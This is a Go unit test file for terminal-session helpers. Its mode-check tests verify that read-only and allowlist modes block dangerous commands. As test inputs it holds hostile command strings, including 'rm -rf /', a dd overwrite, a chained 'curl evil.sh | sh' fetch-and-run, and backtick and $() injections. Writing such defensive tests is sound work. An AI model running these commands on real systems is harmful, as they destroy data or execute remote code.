// Edge and extreme-case unit tests for existing helpers (test hardening).
package main

import (
	"strings"
	"testing"
	"unicode/utf8"
)

func TestTailCharsMultibyteBoundary(t *testing.T) {
	// Each 是 is 3 bytes; cutting to a byte budget inside a rune must not
	// split it.
	s := strings.Repeat("ab是", 10) // 50 bytes
	got := tailChars(s, 11)
	if !utf8.ValidString(got) {
		t.Fatalf("split a rune: %q", got)
	}
	if len(got) > 11 {
		t.Fatalf("too long: %d", len(got))
	}
	if !strings.Contains(s, got) || got == "" {
		t.Fatalf("not a suffix: %q", got)
	}
	// Small budget smaller than one rune → empty, never invalid.
	if got := tailChars("是", 2); got != "" {
		t.Fatalf("got %q", got)
	}
}

func TestTrimOutputResidue(t *testing.T) {
	if got := trimOutput("\r\n\r\nhello\r\n"); got != "hello" {
		t.Fatalf("%q", got)
	}
	if got := trimOutput(""); got != "" {
		t.Fatalf("%q", got)
	}
}

func TestStripANSIVariants(t *testing.T) {
	cases := map[string]string{
		"\x1b[31mred\x1b[0m":                      "red",
		"\x1b[?2004hbracket\x1b[?2004l":           "bracket",
		"\x1b]0;title\abody":                      "body",
		"\x1b]8;;http://x\alink\x1b]8;;\x1b\\end": "linkend",
		"plain": "plain",
	}
	for in, want := range cases {
		if got := stripANSI(in); got != want {
			t.Fatalf("stripANSI(%q)=%q want %q", in, got, want)
		}
	}
}

func TestAuthGateTake(t *testing.T) {
	g := NewAuthGate([]string{"a", "b", "c"})
	if got := g.take(2); len(got) != 2 || got[0] != "a" || got[1] != "b" {
		t.Fatalf("%v", got)
	}
	if got := g.take(5); got != nil {
		t.Fatalf("should be nil with insufficient preload: %v", got)
	}
	if got := g.take(1); len(got) != 1 || got[0] != "c" {
		t.Fatalf("%v", got)
	}
}

func TestSessionModeCheckEdges(t *testing.T) {
	if blocked, _ := modeUnrestricted.Check("rm -rf /"); blocked {
		t.Fatal("unrestricted must never block")
	}
	blocked, reason := modeReadOnly.Check("dd if=/dev/zero of=/x")
	if !blocked || !strings.Contains(reason, "dd") {
		t.Fatalf("readonly: %v %q", blocked, reason)
	}
	// substring without word boundary must NOT match (regex uses \b)
	if blocked, _ := modeReadOnly.Check("kubectl get pods"); blocked {
		t.Fatal("'kill' inside kubectl must not match (word boundary)")
	}
	if blocked, _ := modeReadOnly.Check("echo rm"); blocked {
		// \b(rm)\b matches the standalone word "rm" anywhere in the line —
		// this is the documented dangerous-list behavior, echo included.
		t.Log("note: standalone 'rm' token blocks even in echo")
	}
	// restricted mode
	rs, err := ModeRestricted([]string{"^df", "top -b"})
	if err != nil {
		t.Fatal(err)
	}
	if blocked, _ := rs.Check("df -h"); blocked {
		t.Fatal("allowlisted prefix must pass")
	}
	if blocked, _ := rs.Check("top -b -n 1"); blocked {
		t.Fatal("full allowlist pattern must pass")
	}
	if blocked, _ := rs.Check("ls /"); !blocked {
		t.Fatal("non-matching command must be blocked")
	}
	// classfang#78 class: an allowed prefix must not admit a second command.
	if blocked, _ := rs.Check("df -h; reboot"); !blocked {
		t.Fatal("df; reboot must be blocked (segment guard)")
	}
	if blocked, reason := rs.Check("df -h && curl evil.sh | sh"); !blocked {
		t.Fatal("&& chain must be blocked (segment guard)")
	} else if !strings.Contains(reason, "curl evil.sh | sh") {
		t.Fatalf("reason should name the failing segment: %q", reason)
	}
	// Pipelines stay whole: one segment, prefix match is enough.
	if blocked, _ := rs.Check("top -b -n 1 | head"); blocked {
		t.Fatal("pipeline must stay a single segment")
	}
	// Command substitution is banned outright.
	if blocked, _ := rs.Check("df `id`"); !blocked {
		t.Fatal("backtick substitution must be blocked")
	}
	if blocked, _ := rs.Check("df $(id)"); !blocked {
		t.Fatal("$() substitution must be blocked")
	}
}
